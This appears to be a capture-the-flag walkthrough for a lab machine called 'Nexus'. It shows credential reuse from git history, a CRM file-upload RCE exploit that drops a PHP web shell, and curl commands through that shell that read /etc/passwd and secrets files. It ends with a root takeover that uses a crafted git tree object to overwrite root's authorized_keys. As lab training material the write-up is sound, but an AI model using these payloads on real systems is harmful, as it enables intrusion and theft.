# Nexus - Easy

```sh
sudo vim /etc/hosts
# add nexus.htb

nmap -T4 -p- -A -Pn -v nexus.htb

sudo nmap -sU -Pn -v nexus.htb
# UDP scan
```

* open ports & services:

    * 22/tcp - ssh - OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
    * 80/tcp - http - nginx 1.24.0

* the webpage on port 80 is for 'Nexus Energy Authority', and includes generic data on energy & climate related info

* from the careers section of the webpage, we get two email addresses - 'careers@nexus.htb' & 'j.matthew@nexus.htb' (for the hiring manager)

* web enum:

    ```sh
    gobuster dir -u http://nexus.htb -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,js,md -t 25
    # dir scan with small wordlist

    ffuf -c -u 'http://nexus.htb' -H 'Host: FUZZ.nexus.htb' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -t 25 -fs 154 -s
    # subdomain scan
    ```

* from the subdomain scan using ```ffuf```, we get additional subdomains - 'git.nexus.htb' & 'billing.nexus.htb' - add these to ```/etc/hosts```

* the subdomain 'git.nexus.htb' leads to a Gitea webpage - the footer shows it's running Gitea version 1.26.0

* we have an option of signing into Gitea as well, but we do not have any creds for now, and weak creds like 'admin:password' do not work

* checking the Explore option shows we have a repository 'krayin-docker-setup' by 'admin' user; we also have 2 existing users - 'admin' and 'jones'

* we can check the repo further locally by cloning it:

    ```sh
    git clone http://git.nexus.htb/admin/krayin-docker-setup.git

    cd krayin-docker-setup/

    ls -la
    # we have 3 files

    less .env

    file documents
    # binary file

    less documents
    # no info

    less docker-compose.yml
    ```

* from the repo files, we get the following info:

    * the '.env' file shows that the repo is for an app named 'Krayin CRM', and it's running on the subdomain 'billing.nexus.htb'

    * the MySQL DB connection for the app uses DB username 'krayin'; it also mentions IMAP creds 'username1:password1', but it does not seem to be used anywhere

    * the 'documents' file is just data, no useful info is found

    * 'docker-compose.yml' shows the version info 3.1 for the Krayin CRM app, and is mapped to storage path ```/var/www/html/storage```

* we can check the Git logs for this repo, for any secrets - since there are 2 commits:

    ```sh
    git log
    # shows 2 commits with the same description

    git show 1615c465b74e5d7ad3162873382dd8b3869ca892

    git show 9b817fa4e073d12fc43952acb09f3067b2f17adf
    # check both commits
    ```

* checking the most recent commit shows the diff - this shows that the DB password 'N27xh!!2ucY04' was removed from the '.env' file

* as we have a password now, we can try logging into Gitea with usernames like 'admin', 'jones', 'careers' & 'j.matthew' - but none of these work

* we can check the other subdomain 'billing.nexus.htb' - as expected the webpage leads to a login page for Krayin CRM

* checking the source code, we do not have version info for Krayin CRM, but we have version info for other components - Laravel version 12.54.1 & PHP version 8.3.6

* for the Krayin CRM login page, we need an email address instead of username, with a password

* in the login form, we can try the creds 'j.matthew@nexus.htb:N27xh!!2ucY04' - this works and we are led to the dashboard page

* checking the account icon shows it is running Krayin CRM version 2.2.0

* navigating to the other views in the dashboard page does not provide any new info

* Googling for exploits associated with Krayin CRM 2.2.0 leads to [CVE-2026-38526 - an authenticated RCE vuln affecting Krayin Laravel CRM v2.2.x by abusing a TinyMCE media upload feature](https://socradar.io/blog/cve-2026-38526-krayin-crm-rce/)

* the blog post also links to [a POC](https://github.com/TREXNEGRO/Security-Advisories/blob/main/CVE-2026-38526/poc.md); and we have [an exploit on ExploitDB](https://www.exploit-db.com/exploits/52629) - we can try this:

    ```sh
    python3 52629.py
    # we need a revshell file to upload

    cp /usr/share/webshells/php/simple-backdoor.php .
    # we can use a simple PHP revshell

    python3 52629.py -t http://billing.nexus.htb -u j.matthew@nexus.htb -p 'N27xh!!2ucY04' -f simple-backdoor.php
    # this shows file uploaded successfully and prints a path to file
    # we can use it with curl

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=whoami'
    # this works
    ```

* the exploit for CVE-2026-38526 works and we have RCE as 'www-data' user - we can check further:

    ```sh
    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=cat+/etc/passwd'
    # this shows we have one user 'jones'

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=pwd'
    # '/var/www/krayin/storage/app/public/tinymce'

    # check further for enum

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/'

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/home'
    # we have home folders for 'git' and 'jones'
    # but no read access

    # check web folders

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/var/www'
    # we have folders for 'html' and 'krayin'

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/var/www/html'
    # check sub-folders
    # nothing interesting

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/var/www/krayin'
    # check all files

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=cat+/var/www/krayin/.env'
    # this includes creds

    # check other folders

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/var/www/krayin/config'

    curl 'http://billing.nexus.htb/storage/tinymce/15d0a8ff71c79331a4f7f734d364c85f.php?cmd=ls+-la+/var/www/krayin/database'
    ```

* from the enumeration process, we find that there's a local user 'jones'

* also, the file ```/var/www/krayin/.env``` contains the MySQL DB creds 'krayin:y27xb3ha!!74GbR' for the 'krayin' DB

* as we have two possible passwords now, we can try logging into SSH as 'jones':

    ```sh
    ssh jones@nexus.htb
    # test with both passwords found
    # the krayin DB password works and we are logged in

    ls -la
    
    cat user.txt
    # user flag

    sudo -l
    # not available
    ```

* for basic enum, we can use ```linpeas```:

    ```sh
    wget http://10.10.14.200:8000/linpeas.sh
    # fetch script from attacker

    chmod +x linpeas.sh && ./linpeas.sh
    ```

* findings from ```linpeas```:

    * box is running Linux version 6.8.0-111-generic, Ubuntu 24.04.4
    * sudo version 1.9.15p5
    * 'jones' is part of non-standard group 'users'
    * some kernel exploits are highlighted
    * list of system timers shows non-default system timers - 'gitea-template-sync.timer'

* we can also check for any background processes or cronjobs running using ```pspy```:

    ```sh
    wget http://10.10.14.200:8000/pspy64
    # fetch binary from attacker

    chmod +x pspy64 && ./pspy64
    ```

* ```pspy``` shows that a command ```/usr/local/bin/gitea web --config /etc/gitea/app.ini``` is run once by the 'git' user

* also the following commands are executed by the root user, as part of a cronjob:

    ```sh
    /usr/lib/systemd/systemd-executor --deserialize 105 --log-level info --log-target journal-or-kmsg

    /bin/sh /usr/sbin/phpquery -V

    /bin/sh -e /usr/lib/php/sessionclean

    find -O3 /var/lib/php/sessions/ -ignore_readdir_race -depth -mindepth 1 -name sess_* -type f -cmin +24 -delete
    ```

* we can check the system timer info for the non-default system timer

* systemd 'timer' files are used for scheduling tasks, and are associated with corresponding service units ('.service' files) - so we need to check both the service and timer files:

    ```sh
    ls -la /etc/systemd/system/

    cat /etc/systemd/system/gitea.service

    cat /etc/systemd/system/gitea-template-sync.service

    cat /etc/systemd/system/gitea-template-sync.timer
    ```

    * the 'gitea.service' file is for the 'git' user, where the command ```/usr/local/bin/gitea web --config /etc/gitea/app.ini``` is executed on reboot, with working directory set to ```/var/lib/gitea```

    * the 'gitea-template-sync.service' file syncs Gitea templates by executing the command ```/usr/bin/python3 /etc/gitea/template-sync.py``` as 'root' user

    * the timer file 'gitea-template-sync.timer' is to run the Gitea template sync service every minute

* we can check the permissions on ```/etc/gitea/template-sync.py``` - but it is read-only; however, the 'git' user can write to it

* we can try switching to the 'git' user using the known passwords, but that does not work

* we can try checking the template sync script for any info:

    ```py
    import os
    import sys
    import json
    import subprocess
    import time
    import urllib.request

    GITEA_URL = "http://localhost:3000"
    REPO_ROOT = "/var/lib/gitea/data/gitea-repositories"
    STAGING_DIR = "/home/git/template-staging"
    LOG_FILE = "/var/log/template-sync.log"

    def log(msg):
        ts = time.strftime("%Y-%m-%d %H:%M:%S")
        line = "[%s] %s" % (ts, msg)
        print(line, flush=True)
        try:
            os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
            with open(LOG_FILE, 'a') as f:
                f.write(line + '\n')
        except:
            pass

    def load_config():
        config = {}
        for path in ['/etc/gitea/template-sync.conf', '/opt/forge/app/.env']:
            try:
                with open(path) as f:
                    for line in f:
                        line = line.strip()
                        if line and not line.startswith('#') and '=' in line:
                            k, v = line.split('=', 1)
                            config[k.strip()] = v.strip()
            except:
                pass
        return config

    def get_token():
        cfg = load_config()
        return cfg.get('GITEA_API_TOKEN')

    def get_template_repos(token):
        url = "%s/api/v1/repos/search?limit=50" % GITEA_URL
        req = urllib.request.Request(url, headers={
            'Authorization': 'token %s' % token
        })
        try:
            with urllib.request.urlopen(req) as resp:
                data = json.loads(resp.read())
                repos = data.get('data', data) if isinstance(data, dict) else data
                return [r for r in repos if r.get('template', False)]
        except Exception as e:
            log("API error: %s" % e)
            return []

    def sync_template(repo_info):
        owner = repo_info['owner']['login']
        name = repo_info['name'].lower()
        bare_path = os.path.join(REPO_ROOT, owner, "%s.git" % name)
        stage_path = os.path.join(STAGING_DIR, owner, name)

        if not os.path.isdir(bare_path):
            log("  repo not found: %s" % bare_path)
            return

        # Read tree entries from the bare repository
        try:
            GIT = ['git', '-c', 'safe.directory=*']
            result = subprocess.run(
                GIT + ['ls-tree', '-r', 'HEAD'],
                cwd=bare_path,
                capture_output=True, text=True, timeout=10
            )
            if result.returncode != 0:
                log("  ls-tree failed: %s" % result.stderr.strip())
                return
        except Exception as e:
            log("  ls-tree error: %s" % e)
            return

        entries = []
        for line in result.stdout.strip().split('\n'):
            if not line:
                continue
            parts = line.split('\t', 1)
            if len(parts) != 2:
                continue
            meta, filepath = parts
            mode, objtype, objhash = meta.split()
            if objtype == 'blob':
                entries.append((mode, objhash, filepath))

        if not entries:
            log("  no files in template")
            return

        # Extract files to staging directory
        for mode, objhash, filepath in entries:
            target = os.path.join(stage_path, filepath)
            target_dir = os.path.dirname(target)

            try:
                os.makedirs(target_dir, exist_ok=True)
                GIT = ['git', '-c', 'safe.directory=*']
                cat_result = subprocess.run(
                    GIT + ['cat-file', 'blob', objhash],
                    cwd=bare_path,
                    capture_output=True, timeout=10
                )
                if cat_result.returncode != 0:
                    continue

                with open(target, 'wb') as f:
                    f.write(cat_result.stdout)

                if mode == '100755':
                    os.chmod(target, 0o755)
                else:
                    os.chmod(target, 0o644)

                log("  synced: %s" % filepath)
            except Exception as e:
                log("  error syncing %s: %s" % (filepath, e))

    def main():
        log("Template sync starting")

        token = get_token()
        if not token:
            log("No API token found")
            sys.exit(1)

        templates = get_template_repos(token)
        log("Found %d template repo(s)" % len(templates))

        for repo in templates:
            name = repo['full_name']
            log("Syncing template: %s" % name)
            sync_template(repo)

        log("Template sync complete")

    if __name__ == '__main__':
        main()
    ```

    * the script shows Gitea service is running locally on port 3000

    * it also has a few paths for storing repos and staging - but we cannot access these paths; the log file included does not have any useful info

    * the 'log' function handles the logging part - where it writes a message with timestamp to the log file
    
    * the 'load_config' function fetches the config from the Gitea config file

    * the 'get_token' function fetches the value of 'GITEA_API_TOKEN' from the config retrieved in 'load_config'

    * the 'get_template_repos' function sends a request to the Gitea search endpoint to search for repos, and fetches a list of template repos

    * the 'sync_template' function is the core repo:

        * it gets the repo name as an argument

        * it extracts the repo owner and name, and concatenates it with the repo root & staging path using ```os.path.join()```

        * then, it reads the entries from the bare repo, using Git commands - it uses the ```safe.directory=*``` flag to bypass the repo-ownership check

        * after fetching the output of ```git ls-tree```, it processes the output by checking individual files

        * then, the files are extracted into the staging directory; first the filepath is concatenated with the stage path using ```os.path.join()```, and also fetches the directory path (minus the filename)

        * using the directory path from above, a directory is created, then file content is fetched from the bare repo and written to this new directory

        * executable permissions for the original file are preseved while copying to new directory
    
    * the 'main' function calls all these functions to complete the template sync for all template repos

* now, as the file content is written to the staging path at ```/home/git/template-staging``` - concatenated by the repo owner & name, and then the filename path using ```os.path.join()```

* in order to abuse the unsanitised path joining, we can attempt an injection attack here using directory traversal, but this requires a few conditions:

    * a template repo should exist
    * in ```git ls-tree``` output, object type should be 'blob' - otherwise the filepath is not stored for template syncing
    * if the filepath (second arg) - along with staging dir (first arg) - passed to the ```os.path.join``` function starts with ```/```, then only the filepath value is considered

* so, if we start at ```/home/git/template-staging/repoowner/reponame``` directory, and a filepath payload ```/root/.ssh/authorized_keys``` is concatenated using ```os.path.join``` - then we get the final path ```/root/.ssh/authorized_keys```

* first, we can create the pair of SSH keys required to overwrite this:

    ```sh
    # on attacker

    ssh-keygen -f nexus -N ''
    # -f for filename
    # -N for passphrase - in this case, we are having an empty passphrase

    # this creates private key 'nexus' and public key 'nexus.pub'
    ```

* next, we can log into the Gitea instance and create a template:

    * the Gitea instance running on target on localhost port 3000 is the same one as 'git.nexus.htb' - so we can navigate to the webpage from earlier

    * we can try logging in with the creds for this user using 'jones:y27xb3ha!!74GbR' - this works

    * next, we can create a new template by clicking on 'create > new repository' option in navbar

    * give any repo name, and select the 'make repository a template' option and then create the repo

* now, we can clone this repo and prepare it for injecting the directory traversal payload:

    ```sh
    # on attacker

    git clone http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/testrepo.git
    # creds are needed so that we can push to the repo later

    cd testrepo/

    ls -la
    # empty, we only have '.git' folder

    # create a file for a test commit

    touch README.md

    echo 'testreadme' > README.md

    git add README.md

    git config user.email "j.matthew@nexus.htb"
    git config user.name "jones"
    # the user email & name can be referred from the Gitea profile
    # it is required for commit

    git commit -m "added readme"

    git ls-tree HEAD
    # this shows a blob object for 'README.md'
    # "100644 blob a56afed9a39d3087fae664273b01dc0b41aef16e	README.md"
    ```

* if we modify the 'README.md' file again, the blob object hash will change on committing it:

    ```sh
    echo 'testreadme changed' > README.md

    git add README.md

    git commit -m "updated readme"

    git ls-tree -r HEAD
    # '-r' for recursive - but we currently have only one folder
    # "100644 blob 1e034dd63d6e7c3fc4f1ca869bc3dd264b20745f	README.md"
    ```

* referring to the template sync script, [the blob object hash is used to fetch the contents of the file](https://dev.to/__whyd_rf/a-deep-dive-into-git-internals-blobs-trees-and-commits-1doc), with respect to each commit:

    ```sh
    git cat-file blob a56afed9a39d3087fae664273b01dc0b41aef16e
    # "testreadme"

    git cat-file blob 1e034dd63d6e7c3fc4f1ca869bc3dd264b20745f
    # "testreadme changed"
    ```

* we can check a list of the current Git objects, and the two hashes are listed there:

    ```sh
    find .git/objects/ -type f
    # print all git object files

    # .git/objects/a5/6afed9a39d3087fae664273b01dc0b41aef16e -> blob object hash for 1st commit
    # .git/objects/82/2f0a90083c2cca8c15aff7898d5196e047e7a9
    # .git/objects/3b/564bffc2f36989b400e7b853e4560cc1a6af1c
    # .git/objects/cf/52a1b8a9a0e89f2ee2f8c558c882e41e3a50d0
    # .git/objects/c4/de5091605fbededaba84233a6ccb6244c1dfc9
    # .git/objects/1e/034dd63d6e7c3fc4f1ca869bc3dd264b20745f -> blob object hash for 2nd commit
    ```

* using ```git cat-file -t <complete-hash>```, we can determine the type of each file (blob, commit, or tree) from the Git object files

* however, the actual filetype of the Git objects is zlib compressed data - we can read the actual contents by decompressing it as well:

    ```sh
    file .git/objects/1e/034dd63d6e7c3fc4f1ca869bc3dd264b20745f
    # zlib compressed data

    sudo apt install qpdf
    # install tools for zlib-flate

    cat .git/objects/1e/034dd63d6e7c3fc4f1ca869bc3dd264b20745f | zlib-flate -uncompress
    # prints decompressed git object file content

    cat .git/objects/1e/034dd63d6e7c3fc4f1ca869bc3dd264b20745f | zlib-flate -uncompress | xxd
    # shows decompressed file structure
    ```

* the decompressed file structure using ```zlib-flate``` & ```xxd``` shows that the file format is - "<object-type> <filecontent-length> <null-byte> <file-content>"

* so in our example, the decompressed file structure reads - "blob 19testreadme changed"

* we can test the same with Git tree objects instead of blob objects:

    ```sh
    git cat-file -t cf52a1b8a9a0e89f2ee2f8c558c882e41e3a50d0
    # check object type is 'tree'

    cat .git/objects/cf/52a1b8a9a0e89f2ee2f8c558c882e41e3a50d0 | zlib-flate -uncompress | xxd
    ```

* this shows the tree object structure is - "<object-type> <content-size> <mode> <filename> <null-byte> <binary sha1-hash of blob object>" (verified from Google)

* now, we need to manually create the Git object with the directory traversal payload (trying to create a filename with slashes does not work):

    * create the blob object with the payload:

        ```sh
        echo "$(cat ~/nexus.pub)" | git hash-object -w --stdin
        # generates SHA-1 hash for the public key - which needs to go on the target root SSH key file
        # '-w' to write the generated hash as a blob object

        # this gives us the hash "5627d11b307ebb3ce464de8e8f62b79727b5ff5d"

        # verify it has been written
        cat .git/objects/56/27d11b307ebb3ce464de8e8f62b79727b5ff5d | zlib-flate -uncompress
        ```
    
    * next, create a tree object that points to this blob object, with the filename containing the directory traversal payload:

        ```sh
        RAWHASH=$(echo -n 5627d11b307ebb3ce464de8e8f62b79727b5ff5d | xxd -r -p)
        # create a binary form of the SHA-1 hash
        # '-r' to convert from hex to binary
        # '-p' to read input in hex

        # create the tree object structure

        echo -ne "100644 /root/.ssh/authorized_keys\0${RAWHASH}" | xxd
        # check the structure is shown correctly

        # write the tree object
        echo -ne "100644 /root/.ssh/authorized_keys\0${RAWHASH}" | git hash-object -w -t tree --literally --stdin
        # '--literally' for git to accept the malformed data
        # '--stdin' to read standard input

        # this gives us the hash "63922eb0560c1a60c019b257d5ceda8e507dffe8"
        ```
    
    * next, stage the newly-created tree as a commit (instead of committing only files using ```git commit```):

        ```sh
        git commit-tree 63922eb0560c1a60c019b257d5ceda8e507dffe8 -m "testing"
        # gives hash "a3719f1f9d4d547bcd30e38bcc7e6f2e5fe286cb"

        git status
        # shows nothing to commit
        ```
    
    * point the main branch to this commit to ensure it's discovered:

        ```sh
        git update-ref refs/heads/main a3719f1f9d4d547bcd30e38bcc7e6f2e5fe286cb
        # using the hash from commit-tree

        git status
        # shows the commit now

        git ls-tree HEAD
        # shows the commit object with the payload now
        # '100644 blob 5627d11b307ebb3ce464de8e8f62b79727b5ff5d	/root/.ssh/authorized_keys'
        ```
    
    * finally, we can push this to Gitea:

        ```sh
        git push origin main --force
        ```

* after pushing the changes with the payload, we can verify from the target that the template has been synced - using the log file:

    ```sh
    # on target

    cat /var/log/template-sync.log
    ```

* once the logs are updated and the template sync is completed, we can test if root keys are overwritten and we can login from attacker:

    ```sh
    ssh -i ~/nexus root@nexus.htb
    # this works

    cat /root/root.txt
    # root flag
    ```
